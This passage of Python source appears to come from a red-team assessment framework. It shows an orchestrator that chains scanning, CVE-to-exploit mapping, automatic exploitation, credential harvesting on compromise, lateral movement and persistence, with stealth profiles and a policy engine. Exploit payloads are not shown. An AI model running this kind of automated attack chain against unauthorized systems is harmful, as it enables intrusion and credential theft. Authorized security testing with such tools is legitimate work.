    def _calc_path_success(self, path: List[AttackGraphEdge]) -> float:
        """Calculate cumulative success probability"""
        prob = 1.0
        for edge in path:
            prob *= edge.success_probability
        return prob

    def _calc_path_noise(self, path: List[AttackGraphEdge]) -> float:
        """Calculate total noise score"""
        return sum(edge.noise_score for edge in path) / max(len(path), 1)

    def _build_technique_heatmap(self, techniques: List[str]) -> Dict[str, int]:
        """Build technique frequency heatmap"""
        heatmap = {}
        for tech in techniques:
            heatmap[tech] = heatmap.get(tech, 0) + 1
        return heatmap

    def _describe_path(self, path: List[AttackGraphEdge]) -> str:
        """Generate human-readable path description"""
        if not path:
            return "No path found"

        steps = []
        for edge in path:
            target_node = self.nodes.get(edge.target)
            target_name = target_node.attributes.get('hostname', edge.target) if target_node else edge.target

            if edge.exploit_id:
                exploit_short = edge.exploit_id.split('/')[-1]
                steps.append(f"{target_name} ({exploit_short})")
            else:
                steps.append(target_name)

        return " → ".join(steps)

    def get_technique_heatmap(self) -> Dict[str, Dict]:
        """Get overall MITRE ATT&CK technique heatmap for all edges"""
        heatmap = {}
        for edge in self.edges.values():
            for tech in edge.mitre_techniques:
                if tech not in heatmap:
                    heatmap[tech] = {
                        'count': 0,
                        'name': MITRE_ATTACK_TECHNIQUES.get(tech, {}).get('name', tech),
                        'tactic': MITRE_ATTACK_TECHNIQUES.get(tech, {}).get('tactic', 'unknown'),
                        'edges': [],
                    }
                heatmap[tech]['count'] += 1
                heatmap[tech]['edges'].append(edge.edge_id)
        return heatmap


class Orchestrator:
    """
    The Brain - Connects all Purple Suite modules into an intelligent pipeline.

    Pipeline Flow:
    1. RECON: DNS, Subdomains, Cloud, API Discovery
    2. SCANNING: Ports, Services, OS Fingerprinting
    3. WEB SECURITY: SSL, Headers, CORS, WAF, Rate Limiting
    4. INTELLIGENCE: CVE Matching, Exploit Mapping
    5. ATTACK SURFACE: Risk Scoring, Pivot Analysis
    6. EXPLOITATION: Exploit Selection, Payload Delivery
    7. POST-EXPLOITATION: Agent Deployment, Credential Harvesting
    8. LATERAL MOVEMENT: Pivot Discovery, Path Optimization
    9. PERSISTENCE: Implant Installation, Cleanup Preparation
    """

    def __init__(self, modules: Dict[str, Any], stealth_mode: str = 'normal',
                 policy: AssessmentPolicy = None):
        self.modules = modules
        self.stealth_mode = stealth_mode
        self.stealth_config = STEALTH_PROFILES.get(stealth_mode, STEALTH_PROFILES['normal'])
        self.state = PipelineState()
        self.active_scan_type = 'connect'
        self.active_scan_modes = ['connect']
        self.active_zombie_host = None
        self.callbacks: Dict[str, List[Callable]] = {
            'on_host_discovered': [],
            'on_cve_found': [],
            'on_exploit_matched': [],
            'on_host_compromised': [],
            'on_credential_captured': [],
            'on_lateral_path_found': [],
            'on_phase_complete': [],
            'on_attack_path_found': [],
            'on_crown_jewel_path': [],  # New: when path to crown jewel found
            'on_technique_used': [],     # New: MITRE ATT&CK technique triggered
        }
        self._stop_flag = False
        self._lock = threading.Lock()

        # Policy Engine - Strategy Knobs
        self.policy = policy or AssessmentPolicy()

        # Attack Graph Engine
        self.attack_graph = AttackGraph()
        # Add attacker node
        self.attack_graph.add_node(AttackGraphNode(
            node_id='attacker',
            node_type='attacker',
            attributes={'role': 'external_attacker'},
        ))

        # Noise/Connection tracking for policy enforcement
        self._connection_count = 0
        self._connections_per_host: Dict[str, int] = {}

        # CVE to Exploit mapping for intelligent chaining
        self.cve_exploit_map = self._build_cve_exploit_map()

        # Service to post-exploitation module mapping
        self.service_post_ex_map = self._build_service_post_ex_map()

        # Loot directory for exporting scan results
        self.loot_dir = None  # Set via set_loot_dir() or run() parameter

        # === Kill Chain Enhancement Modules ===
        # Advanced Recon - Better banner grabbing and version detection
        self.advanced_recon = None
        if ADVANCED_RECON_AVAILABLE:
            try:
                self.advanced_recon = AdvancedRecon(timeout=self.stealth_config.get('timeout', 10))
            except Exception:
                pass

        # Exploit Executor - Retry logic and session tracking
        self.exploit_executor = None
        if EXPLOIT_EXECUTOR_AVAILABLE:
            try:
                self.exploit_executor = ExploitExecutor(
                    max_retries=3,
                    timeout=self.stealth_config.get('timeout', 30)
                )
            except Exception:
                pass

        # Smart Orchestrator - Exploit prioritization by CVSS/success rate
        self.smart_orchestrator = None
        if SMART_ORCHESTRATOR_AVAILABLE:
            try:
                self.smart_orchestrator = SmartOrchestrator()
            except Exception:
                pass

        # Advanced Post-Exploitation - Multi-method credential extraction
        self.advanced_postex = None
        if ADVANCED_POSTEX_AVAILABLE:
            try:
                self.advanced_postex = AdvancedPostEx()
            except Exception:
                pass

        # Resilience - Circuit breaker for external services
        self.circuit_breakers = {}
        if RESILIENCE_AVAILABLE and CircuitBreaker:
            try:
                self.circuit_breakers['c2'] = CircuitBreaker('c2_comms', failure_threshold=5, cooldown_seconds=60)
                self.circuit_breakers['exploit'] = CircuitBreaker('exploit_service', failure_threshold=3, cooldown_seconds=30)
            except Exception:
                pass

        # Auto-load all exploit, post-ex, and auxiliary modules
        self.module_registry = None
        self.loaded_module_stats = {}
        if MODULE_LOADER_AVAILABLE and auto_load_modules:
            try:
                # Auto-discover and load all modules from the modules directory
                modules_dir = os.path.join(_current_dir, 'modules')
                self.loaded_module_stats = auto_load_modules(modules_dir)
                self.module_registry = get_module_registry()
            except Exception:
                pass

        # === Additional Recon/Security Modules ===
        # CORS Scanner
        self.cors_scanner = None
        if CORS_SCANNER_AVAILABLE and CORSScanner:
            try:
                self.cors_scanner = CORSScanner()
            except Exception:
                pass

        # WAF Detector
        self.waf_detector = None
        if WAF_DETECTOR_AVAILABLE and WAFDetector:
            try:
                self.waf_detector = WAFDetector()
            except Exception:
                pass

        # SSL Analyzer
        self.ssl_analyzer = None
        if SSL_ANALYZER_AVAILABLE and SSLAnalyzer:
            try:
                self.ssl_analyzer = SSLAnalyzer()
            except Exception:
                pass

        # Header Auditor
        self.header_auditor = None
        if HEADER_AUDITOR_AVAILABLE and HeaderAuditor:
            try:
                self.header_auditor = HeaderAuditor()
            except Exception:
                pass

        # Email Security Scanner
        self.email_scanner = None
        if EMAIL_SECURITY_AVAILABLE and EmailSecurityScanner:
            try:
                self.email_scanner = EmailSecurityScanner()
            except Exception:
                pass

        # Rate Limit Scanner
        self.rate_scanner = None
        if RATE_LIMITER_AVAILABLE and RateLimitScanner:
            try:
                self.rate_scanner = RateLimitScanner()
            except Exception:
                pass

        # Cloud Mapper
        self.cloud_mapper = None
        if CLOUD_MAPPER_AVAILABLE and CloudMapper:
            try:
                self.cloud_mapper = CloudMapper()
            except Exception:
                pass

        # Passive threat-intelligence enrichment (Shodan, OTX, VT, GitHub, etc.)
        self.threat_intel = None
        if THREAT_INTEL_AVAILABLE and ThreatIntelEnricher:
            try:
                self.threat_intel = ThreatIntelEnricher.from_default_config()
            except Exception:
                pass

        # Auto-register post-exploitation callback on host compromise
        self.register_callback('on_host_compromised', self._auto_postex_on_compromise)

    def _auto_postex_on_compromise(self, data: Dict[str, Any]):
        """
        Automatically trigger post-exploitation when a host is compromised.
        This bridges the gap between exploitation and post-ex phases.
        """
        host = data.get('host')
        if not host:
            return

        profile = self.state.hosts.get(host)
        if not profile:
            return

        # Detect platform
        os_fp = profile.os_fingerprint.lower() if profile.os_fingerprint else ''
        platform = 'windows' if 'windows' in os_fp else 'linux'
        is_admin = True  # Assume admin access from exploit

        # Immediate post-exploitation with AdvancedPostEx
        if self.advanced_postex:
            try:
                # Extract credentials immediately
                credentials = self.advanced_postex.extract_all_credentials(
                    host=host,
                    platform=platform,
                    is_admin=is_admin
                )

                if credentials:
                    for cred in credentials:
                        if isinstance(cred, dict):
                            cred_dict = {
                                'username': cred.get('username', ''),
                                'credential_type': cred.get('type', cred.get('credential_type', 'password')),
                                'service': cred.get('source', 'auto_extracted'),
                                'access_level': 'admin' if is_admin else 'user',
                                'verified': True,
                            }
                        else:
                            cred_dict = {
                                'username': getattr(cred, 'username', ''),
                                'credential_type': getattr(cred, 'credential_type', 'password'),
                                'service': getattr(cred, 'source', 'auto_extracted'),
                                'access_level': 'admin' if is_admin else 'user',
                                'verified': True,
                            }
                        if cred_dict not in profile.credentials:
                            profile.credentials.append(cred_dict)
                            self._emit('on_credential_captured', {
                                'host': host,
                                'credential': cred_dict
                            })

                # Plan lateral movement based on new credentials
                discovered_hosts = list(self.state.hosts.keys())
                lateral_moves = self.advanced_postex.plan_lateral_movement(
                    current_host=host,
                    discovered_hosts=discovered_hosts,
                    extracted_credentials=credentials or []
                )

                if lateral_moves:
                    for move in lateral_moves:
                        if isinstance(move, dict):
                            target = move.get('target', '')
                            technique = move.get('technique', 'unknown')
                        else:
                            target = getattr(move, 'target', '')
                            technique = getattr(move, 'technique', 'unknown')
                        if target and target != host:
                            path_info = {
                                'target': target,
                                'technique': technique,
                                'credential_based': True,
                                'from_host': host
                            }
                            if path_info not in profile.lateral_paths:
                                profile.lateral_paths.append(path_info)
                                self._emit('on_lateral_path_found', {
                                    'from': host,
                                    'to': target,
                                    'technique': technique
                                })

            except Exception:
                pass  # Graceful fallback

        # Also queue service-specific post-ex modules
        for svc in profile.services:
            if not isinstance(svc, dict):
                continue
            service_name = svc.get('service', '')
            if service_name in self.service_post_ex_map:
                for post_ex_module in self.service_post_ex_map[service_name][:2]:
                    self._emit('on_phase_complete', {
                        'phase': 'post_exploitation',
                        'module': post_ex_module,
                        'host': host,
                        'auto_triggered': True
                    })

    def _build_cve_exploit_map(self) -> Dict[str, List[str]]:
        """Map CVEs to available exploits for intelligent chaining"""
        mapping = {
            # Windows SMB
            'CVE-2017-0144': ['exploit/windows/smb/ms17_010_eternalblue', 'exploit/windows/smb/ms17_010_psexec'],
            'CVE-2020-0796': ['exploit/windows/smb/cve_2020_0796_smbghost'],
            'CVE-2020-1472': ['exploit/windows/netlogon/cve_2020_1472_zerologon'],
            # Windows RDP
            'CVE-2019-0708': ['exploit/windows/rdp/cve_2019_0708_bluekeep'],
            'CVE-2019-1181': ['exploit/windows/rdp/cve_2019_1181_dejablue'],
            # Linux
            'CVE-2021-4034': ['exploit/linux/local/cve_2021_4034_pwnkit'],
            'CVE-2021-3156': ['exploit/linux/local/cve_2021_3156_sudo_heap'],
            'CVE-2016-5195': ['exploit/linux/local/cve_2016_5195_dirtycow'],
            # Web
            'CVE-2021-44228': ['exploit/multi/http/log4shell', 'exploit/multi/http/log4j_rce'],
            'CVE-2021-26855': ['exploit/windows/http/exchange_proxylogon'],
            'CVE-2021-34473': ['exploit/windows/http/exchange_proxyshell'],
            'CVE-2023-22515': ['exploit/multi/http/confluence_auth_bypass'],
            # SSH
            'CVE-2018-15473': ['auxiliary/scanner/ssh/ssh_enumusers'],
            # Database
            'CVE-2012-2122': ['exploit/mysql/mysql_auth_bypass'],
            'CVE-2020-1938': ['exploit/multi/http/tomcat_ghostcat'],
        }
        return mapping

    def _build_service_post_ex_map(self) -> Dict[str, List[str]]:
        """Map services to post-exploitation modules"""
        return {
            'smb': ['post/windows/gather/credentials/credential_collector',
                   'post/windows/gather/hashdump',
                   'post/multi/gather/ssh_creds'],
            'rdp': ['post/windows/gather/credentials/credential_collector',
                   'post/windows/manage/enable_rdp'],
            'ssh': ['post/linux/gather/hashdump',
                   'post/multi/gather/ssh_creds',
                   'post/linux/gather/enum_configs'],
            'winrm': ['post/windows/gather/credentials/credential_collector',
                     'post/windows/escalate/getsystem'],
            'mssql': ['post/windows/gather/credentials/mssql_local_auth',
                     'auxiliary/admin/mssql/mssql_exec'],
            'mysql': ['post/multi/gather/mysql_creds',
                     'auxiliary/admin/mysql/mysql_sql'],
            'http': ['post/multi/gather/firefox_creds',
                    'post/multi/gather/chrome_creds'],
            'ldap': ['post/windows/gather/credentials/domain_hashdump',
                    'auxiliary/gather/ldap_hashdump'],
        }

    def set_stealth_mode(self, mode: str):
        """Update stealth mode - applies to ALL modules"""
        if mode in STEALTH_PROFILES:
            self.stealth_mode = mode
            self.stealth_config = STEALTH_PROFILES[mode]
            # Apply to all modules that support stealth
            for name, module in self.modules.items():
                if hasattr(module, 'set_stealth'):
                    module.set_stealth(self.stealth_config)
                elif hasattr(module, 'stealth_config'):
                    module.stealth_config = self.stealth_config
                elif hasattr(module, 'threads'):
                    module.threads = self.stealth_config['threads']
                elif hasattr(module, 'delay'):
                    module.delay = self.stealth_config['delay_min']

    def set_policy(self, policy: AssessmentPolicy):
        """Update assessment policy"""
        self.policy = policy
        # Adjust stealth based on policy
        if policy.prefer_stealth_over_speed and self.stealth_mode in ['aggressive', 'insane']:
            self.set_stealth_mode('normal')

    def set_crown_jewels(self, targets: List[str]):
        """Set crown jewels (high-value targets) for path computation"""
        self.policy.crown_jewels = targets
        # Mark in attack graph
        for target in targets:
            if target in self.attack_graph.nodes:
                self.attack_graph.nodes[target].node_type = 'crown_jewel'

    def check_policy(self, action: str, target: str = None) -> bool:
        """
        Check if action is allowed by current policy.

        Returns True if action should proceed, False if blocked.
        """
        # Check noise budget
        if self._connection_count >= self.policy.noise_budget:
            return False

        # Check per-host connection limit
        if target and self._connections_per_host.get(target, 0) >= self.policy.max_connections_per_host:
            return False

        # Check forbidden networks
        if target:
            for forbidden in self.policy.forbidden_networks:
                if self._ip_in_cidr(target, forbidden):
                    return False

        # Check objective-based restrictions
        if self.policy.objective == 'perimeter_only' and action in ['pivot', 'lateral']:
            return False
        if self.policy.objective == 'prove_rce' and action in ['persist', 'exfil']:
            return False

        # Check safety mode
        if self.policy.safety_mode == 'safe_check' and action in ['exploit', 'persist', 'exfil']:
            return False
        if self.policy.safety_mode == 'exploit_no_persist' and action in ['persist']:
            return False

        return True

    def _ip_in_cidr(self, ip: str, cidr: str) -> bool:
        """Check if IP is in CIDR range (basic implementation)"""
        try:
            import ipaddress
            return ipaddress.ip_address(ip) in ipaddress.ip_network(cidr, strict=False)
        except Exception:
            return False

    def track_connection(self, target: str):
        """Track connection for policy enforcement"""
        self._connection_count += 1
        self._connections_per_host[target] = self._connections_per_host.get(target, 0) + 1

    def find_crown_jewel_paths(self) -> List[Dict]:
        """
        Find optimal attack paths to crown jewels.

        Returns paths ranked by success probability with MITRE ATT&CK overlay.
        """
        if not self.policy.crown_jewels:
            return []

        paths = self.attack_graph.find_paths_to_crown_jewels(self.policy.crown_jewels)

        for path_info in paths:
            self._emit('on_crown_jewel_path', path_info)

        return paths

    def get_attack_recommendation(self) -> Dict:
        """
        Get AI-recommended next action based on current state.

        Returns recommendation like:
        "Best attack route to crown jewels: Web GW → Struts OGNL → Pivot → SMB → DC Zerologon"
        """
        recommendation = {
            'action': None,
            'target': None,
            'exploit': None,
            'path_description': None,
            'mitre_techniques': [],
            'confidence': 0.0,
            'noise_estimate': 0.0,
        }

        # Find best path to crown jewels
        if self.policy.crown_jewels:
            paths = self.find_crown_jewel_paths()
            if paths:
                best_path = paths[0]
                recommendation['action'] = 'execute_path'
                recommendation['target'] = best_path['target']
                recommendation['path_description'] = best_path['description']
                recommendation['mitre_techniques'] = best_path['techniques']
                recommendation['confidence'] = best_path['total_success_prob']
                recommendation['noise_estimate'] = best_path['total_noise']

                if best_path['path']:
                    first_edge = best_path['path'][0]
                    recommendation['exploit'] = first_edge.exploit_id
                return recommendation

        # No crown jewels - find highest value target
        highest_risk = None
        highest_score = 0

        for ip, profile in self.state.hosts.items():
            if profile.risk_score > highest_score and profile.exploits:
                highest_score = profile.risk_score
                highest_risk = profile

        if highest_risk:
            # Prioritize by policy
            if self.policy.prioritize_cloud_exposure and highest_risk.cloud_resources:
                recommendation['action'] = 'exploit_cloud'
            else:
                recommendation['action'] = 'exploit'

            recommendation['target'] = highest_risk.ip
            if highest_risk.exploits:
                best_exploit = max(highest_risk.exploits,
                                   key=lambda e: 1.0 if e.get('reliability') == 'excellent' else 0.5)
                recommendation['exploit'] = best_exploit.get('id')
                recommendation['confidence'] = 0.8 if best_exploit.get('reliability') == 'excellent' else 0.5

        return recommendation

    def get_technique_heatmap(self) -> Dict[str, Dict]:
        """Get live MITRE ATT&CK technique heatmap"""
        return self.attack_graph.get_technique_heatmap()

    def register_callback(self, event: str, callback: Callable):
        """Register callback for pipeline events"""
        if event in self.callbacks:
            self.callbacks[event].append(callback)

    def _emit(self, event: str, data: Any):
        """Emit event to all registered callbacks"""
        for callback in self.callbacks.get(event, []):
            try:
                callback(data)
            except Exception:
                pass

    def stop(self):
        """Stop the pipeline"""
        self._stop_flag = True

    def run_full_pipeline(self, target: str, auto_exploit: bool = False,
                          auto_lateral: bool = False, auto_persist: bool = False,
                          scan_type: str = 'connect',
                          scan_modes: Optional[List[str]] = None) -> PipelineState:
        """
        Run the complete intelligent pipeline.

        Args:
            target: Target IP, domain, or CIDR range
            auto_exploit: Automatically exploit discovered vulnerabilities
            auto_lateral: Automatically attempt lateral movement
            auto_persist: Automatically establish persistence
            scan_type: Selected scan mode, or 'full' to run all modes
            scan_modes: Optional explicit scan mode list from the GUI
        """
        self._stop_flag = False
        self.state = PipelineState()
        self.state.target = target  # Store target for loot export
        self.active_scan_type = str(scan_type or 'connect').lower()
        self.active_scan_modes = self._normalize_scan_modes(self.active_scan_type, scan_modes)
        self.state.unified_risk_report['scan_configuration'] = {
            'scan_type': self.active_scan_type,
            'scan_modes': self.active_scan_modes,
            'all_scan_modes': self.active_scan_type == 'full' or len(self.active_scan_modes) > 1,
        }

        try:
            # Phase 1: Reconnaissance
            self._phase_recon(target)
            if self._stop_flag: return self.state

            # Phase 2: Scanning
            self._phase_scanning(target)
            if self._stop_flag: return self.state

            # Phase 3: Web Security Analysis
            self._phase_web_security(target)
            if self._stop_flag: return self.state

            # Phase 4: Intelligence (CVE + Exploit Mapping)
            self._phase_intelligence()
            if self._stop_flag: return self.state

            # Phase 5: Attack Surface & Risk Scoring
            self._phase_attack_surface()
            if self._stop_flag: return self.state

            # Phase 6: Attack Path Discovery
            self._phase_attack_paths()
            if self._stop_flag: return self.state

            # Phase 7: Exploitation (if enabled)
            if auto_exploit:
                self._phase_exploitation()
                if self._stop_flag: return self.state

            # Phase 8: Lateral Movement (if enabled)
            if auto_lateral and self._has_compromised_hosts():
                self._phase_lateral_movement()
                if self._stop_flag: return self.state

            # Phase 9: Persistence (if enabled)
            if auto_persist and self._has_compromised_hosts():
                self._phase_persistence()

            # Generate unified report
            self._generate_unified_report()

        except Exception as e:
            self.state.phase = f"error: {str(e)}"

        return self.state

    def _phase_recon(self, target: str):
        """Phase 1: Comprehensive Reconnaissance"""
        self.state.phase = "recon"
        self.state.progress = 5

        recon_results = {
            'dns': [],
            'subdomains': [],
            'cloud': [],
            'apis': [],
            'js_secrets': [],
            'emails': [],
            'takeover_risks': [],
            'threat_intel': {},
        }

        # DNS Enumeration (via deep_scanner)
        if 'deep_scanner' in self.modules:
            try:
                scanner = self.modules['deep_scanner']
                if hasattr(scanner, 'dns_enum'):
                    recon_results['dns'] = scanner.dns_enum(target)
            except Exception:
                pass

        # Subdomain Discovery
        if 'subdomain_takeover' in self.modules:
            try:
                checker = self.modules['subdomain_takeover']
                result = checker.check(target)
                if hasattr(result, '__dataclass_fields__'):
                    result = asdict(result)
                recon_results['subdomains'] = result.get('subdomains', [])
                recon_results['takeover_risks'] = result.get('vulnerable', [])
            except Exception:
                pass

        # Cloud Resource Discovery - check both modules dict and direct attribute
        cloud_module = self.modules.get('cloud_mapper') or self.cloud_mapper
        if cloud_module:
            try:
                if hasattr(cloud_module, 'scan'):
                    result = cloud_module.scan(target)
                elif hasattr(cloud_module, 'map'):
                    result = cloud_module.map(target)
                else:
                    result = None
                if result:
                    if hasattr(result, '__dataclass_fields__'):
                        result = asdict(result)
                    recon_results['cloud'] = result.get('resources', []) if isinstance(result, dict) else result
            except Exception:
                pass

        # API Endpoint Discovery
        if 'api_discovery' in self.modules:
            try:
                api = self.modules['api_discovery']
                result = api.discover(target if target.startswith('http') else f'https://{target}')
                if hasattr(result, '__dataclass_fields__'):
                    result = asdict(result)
                recon_results['apis'] = result.get('endpoints', [])
            except Exception:
                pass

        # JS Secret Analysis
        if 'js_analyzer' in self.modules:
            try:
                js = self.modules['js_analyzer']
                result = js.analyze(target if target.startswith('http') else f'https://{target}')
                if hasattr(result, '__dataclass_fields__'):
                    result = asdict(result)
                recon_results['js_secrets'] = result.get('secrets', [])
            except Exception:
                pass

        # Email Security Check - check both modules dict and direct attribute
        email_module = self.modules.get('email_security') or self.email_scanner
        if email_module:
            try:
                if hasattr(email_module, 'check'):
                    result = email_module.check(target)
                elif hasattr(email_module, 'scan'):
                    result = email_module.scan(target)
                else:
                    result = None
                if result:
                    if hasattr(result, '__dataclass_fields__'):
                        result = asdict(result)
                    recon_results['emails'] = [result] if isinstance(result, dict) else result
            except Exception:
                pass

        # Passive Threat Intelligence Enrichment
        threat_intel_module = self.modules.get('threat_intel') or self.threat_intel
        if threat_intel_module:
            try:
                intel_targets = self._build_threat_intel_targets(target, recon_results)
                recon_results['threat_intel'] = {
                    'key_status': threat_intel_module.key_status() if hasattr(threat_intel_module, 'key_status') else {},
                    'results': threat_intel_module.enrich_many(intel_targets, limit=25)
                    if hasattr(threat_intel_module, 'enrich_many')
                    else [],
                }
            except Exception as e:
                recon_results['threat_intel'] = {'error': str(e)[:200]}

        # Store recon in state
        self.state.unified_risk_report['recon'] = recon_results
        self.state.progress = 15
        self._emit('on_phase_complete', {'phase': 'recon', 'results': recon_results})

    def _build_threat_intel_targets(self, target: str, recon_results: Dict[str, Any]) -> List[str]:
        """Build a bounded, de-duplicated passive-intel target list."""
        targets: List[str] = [target]

        for entry in recon_results.get('subdomains', []) or []:
            if isinstance(entry, str):
                targets.append(entry)
            elif isinstance(entry, dict):
                targets.extend([
                    entry.get('host', ''),
                    entry.get('hostname', ''),
                    entry.get('domain', ''),
                    entry.get('name', ''),
                ])

        for entry in recon_results.get('dns', []) or []:
            if isinstance(entry, str):
                targets.append(entry)
            elif isinstance(entry, dict):
                targets.extend([
                    entry.get('ip', ''),
                    entry.get('value', ''),
                    entry.get('host', ''),
                    entry.get('hostname', ''),
                ])

        seen = set()
        cleaned: List[str] = []
        for value in targets:
            normalized = str(value or '').strip().strip('.')
            if not normalized or normalized in seen:
                continue
            seen.add(normalized)
            cleaned.append(normalized)
            if len(cleaned) >= 25:
                break
        return cleaned

    def _normalize_scan_modes(self, scan_type: str = 'connect',
                              scan_modes: Optional[List[str]] = None) -> List[str]:
        """Resolve wizard scan selection into an ordered list of executable modes."""
        if scan_modes:
            requested = [str(mode or '').lower().strip() for mode in scan_modes]
        elif str(scan_type or '').lower() == 'full':
            requested = FULL_SCAN_MODES
        else:
            requested = [str(scan_type or 'connect').lower().strip()]

        normalized = []
        for mode in requested:
            if mode == 'full':
                for full_mode in FULL_SCAN_MODES:
                    if full_mode not in normalized:
                        normalized.append(full_mode)
            elif mode in FULL_SCAN_MODES and mode not in normalized:
                normalized.append(mode)

        return normalized or ['connect']

    def _scan_ports_for_modes(self, scanner: Any) -> List[int]:
        """Use the scanner's full port set so all packet modes test the same surface."""
        ports = getattr(scanner, 'FULL_PORTS', None) or getattr(scanner, 'COMMON_PORTS', None)
        if not ports:
            return [21, 22, 25, 53, 80, 110, 139, 143, 443, 445, 587, 993, 995, 1433, 3306, 3389, 5432, 5900, 6379, 8080]
        return sorted({int(port) for port in ports if isinstance(port, int) or str(port).isdigit()})

    def _safe_resolve_scan_target(self, target: str) -> str:
        """Resolve domains for raw packet modes; return the original IP on failure."""
        try:
            return socket.gethostbyname(target)
        except Exception:
            return target

    def _service_name_for_port(self, scanner: Any, port: int, protocol: str = 'tcp') -> str:
        service_map = getattr(scanner, 'PORT_SERVICE_MAP', {}) or {}
        if protocol == 'udp' and port == 53:
            return 'dns'
        return service_map.get(port, 'unknown')

    def _raw_state_value(self, value: Any) -> str:
        if hasattr(value, 'value'):
            return str(value.value)
        return str(value or '').lower()

    def _raw_result_to_dict(self, result: Any, mode: str, scanner: Any) -> Dict[str, Any]:
        data = asdict(result) if hasattr(result, '__dataclass_fields__') else dict(result or {})
        port = int(data.get('port') or 0)
        state = self._raw_state_value(data.get('state'))
        protocol = 'udp' if mode == 'udp' else 'tcp'
        scan_type = data.get('scan_type')
        data['scan_type'] = scan_type.value if hasattr(scan_type, 'value') else str(scan_type or mode)
        data['state'] = state
        data['protocol'] = protocol
        data['service'] = self._service_name_for_port(scanner, port, protocol)
        return data

    def _merge_services(self, existing: List[Dict[str, Any]], additions: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Merge service rows by protocol/port without overwriting richer banners."""
        merged: Dict[tuple, Dict[str, Any]] = {}
        for service in list(existing or []) + list(additions or []):
            if not isinstance(service, dict):
                continue
            port = service.get('port')
            protocol = service.get('protocol', 'tcp')
            if port is None:
                continue
            key = (protocol, int(port))
            if key not in merged:
                merged[key] = dict(service)
                continue
            current = merged[key]
            for field, value in service.items():
                if value and not current.get(field):
                    current[field] = value
        return sorted(merged.values(), key=lambda item: (str(item.get('protocol', 'tcp')), int(item.get('port') or 0)))

    def _run_deep_service_scan(self, scanner: Any, target: str) -> Dict[str, Any]:
        """Run the existing TCP service/version scan once for authoritative services."""
        result = scanner.deep_scan(target, scan_type='full', verbose=True)
        if hasattr(result, '__dataclass_fields__'):
            result = asdict(result)
        return result if isinstance(result, dict) else {}

    def _run_raw_scan_mode(self, mode: str, raw_target: str, ports: List[int],
                           scanner: Any) -> Dict[str, Any]:
        """Run one raw packet mode and return normalized telemetry."""
        mode_result: Dict[str, Any] = {
            'mode': mode,
            'status': 'skipped',
            'reason': '',
            'ports_requested': len(ports),
            'ports_observed': 0,
            'open_or_unfiltered': 0,
            'results': [],
        }

        if mode == 'connect':
            mode_result.update({'status': 'completed', 'reason': 'covered by deep TCP connect service scan'})
            return mode_result

        if mode == 'idle':
            mode_result['reason'] = 'idle/zombie scan requires a configured zombie host'
            return mode_result

        if mode not in RAW_SCAN_MODES:
            mode_result['reason'] = 'unsupported scan mode'
            return mode_result

        if not RAW_PACKET_AVAILABLE or RawPacketEngine is None:
            mode_result['reason'] = 'raw packet engine is not installed'
            return mode_result

        engine = RawPacketEngine()
        try:
            if not getattr(engine, 'admin_mode', False):
                mode_result['reason'] = 'administrator privileges required for raw packet mode'
                return mode_result

            scan_func = getattr(engine, f'{mode}_scan', None)
            if not scan_func:
                mode_result['reason'] = f'{mode} scan is not implemented by raw packet engine'
                return mode_result

            raw_results = scan_func(raw_target, ports)
            normalized = [self._raw_result_to_dict(item, mode, scanner) for item in raw_results]
            interesting = [
                item for item in normalized
                if item.get('state') in {'open', 'open|filtered', 'unfiltered'}
            ]
            mode_result.update({
                'status': 'completed',
                'reason': 'raw packet scan completed',
                'ports_observed': len(normalized),
                'open_or_unfiltered': len(interesting),
                'results': interesting[:250],
            })
            return mode_result
        except Exception as e:
            mode_result.update({'status': 'error', 'reason': str(e)})
            return mode_result
        finally:
            try:
                engine.close()
            except Exception:
                pass

    def _scan_single_host_with_modes(self, scanner: Any, clean_target: str) -> Optional[Dict[str, Any]]:
        """Run service detection plus the requested packet modes for one target."""
        ports = self._scan_ports_for_modes(scanner)
        modes = list(self.active_scan_modes)
        scan_report = {
            'target': clean_target,
            'scan_type': self.active_scan_type,
            'modes_requested': modes,
            'ports_requested': len(ports),
            'raw_packet_available': RAW_PACKET_AVAILABLE,
            'raw_packet_admin': False,
            'mode_results': [],
        }

        result = self._run_deep_service_scan(scanner, clean_target)
        if not result:
            result = {
                'target': clean_target,
                'ip': self._safe_resolve_scan_target(clean_target),
                'timestamp': datetime.now().isoformat(),
                'services': [],
                'os_fingerprint': {},
                'scan_time': 0,
            }

        raw_target = self._safe_resolve_scan_target(clean_target)
        for mode in modes:
            mode_result = self._run_raw_scan_mode(mode, raw_target, ports, scanner)
            scan_report['mode_results'].append(mode_result)
            if mode_result.get('status') == 'completed' and mode in RAW_SCAN_MODES:
                additions = []
                for item in mode_result.get('results', []):
                    if item.get('state') not in {'open', 'open|filtered'}:
                        continue
                    additions.append({
                        'port': item.get('port'),
                        'service': item.get('service', 'unknown'),
                        'version': '',
                        'banner': '',
                        'state': item.get('state'),
                        'protocol': item.get('protocol', 'tcp'),
                        'risk': 0,
                        'scan_type': item.get('scan_type', mode),
                    })
                result['services'] = self._merge_services(result.get('services', []), additions)

        if RAW_PACKET_AVAILABLE and RawPacketEngine is not None:
            try:
                probe_engine = RawPacketEngine()
                scan_report['raw_packet_admin'] = bool(getattr(probe_engine, 'admin_mode', False))
                probe_engine.close()
            except Exception:
                scan_report['raw_packet_admin'] = False

        result['scan_modes'] = scan_report
        self.state.unified_risk_report.setdefault('scan_modes', []).append(scan_report)
        return result

    def _phase_scanning(self, target: str):
        """Phase 2: Port Scanning & Service Detection"""
        self.state.phase = "scanning"
        self.state.progress = 20

        hosts = []

        # Clean URL - strip protocol and path
        clean_target = target.replace('https://', '').replace('http://', '').split('/')[0].strip()

        if 'deep_scanner' in self.modules:
            scanner = self.modules['deep_scanner']

            # Handle CIDR ranges
            if '/' in clean_target and not '.' in clean_target.split('/')[-1]:
                try:
                    if hasattr(scanner, 'scan_range'):
                        results = scanner.scan_range(clean_target)
                        for result in results:
                            if hasattr(result, '__dataclass_fields__'):
                                result = asdict(result)
                            host_ip = result.get('target', result.get('ip', ''))
                            if host_ip and (result.get('services') or result.get('host_up')):
                                hosts.append(result)
                except Exception as e:
                    self._emit('on_error', {'phase': 'scanning', 'error': f'Range scan failed: {e}'})
            else:
                # Single host scan
                try:
                    result = self._scan_single_host_with_modes(scanner, clean_target)
                    if result.get('services'):
                        hosts.append(result)
                        self._emit('on_scan_progress', {'target': clean_target, 'services': len(result.get('services', []))})
                except Exception as e:
                    self._emit('on_error', {'phase': 'scanning', 'error': f'Scan failed: {e}'})

        # Create host profiles
        for host_data in hosts:
            # Get IP - prefer resolved IP over original target
            ip = host_data.get('ip', host_data.get('target', ''))
            if not ip:
                continue
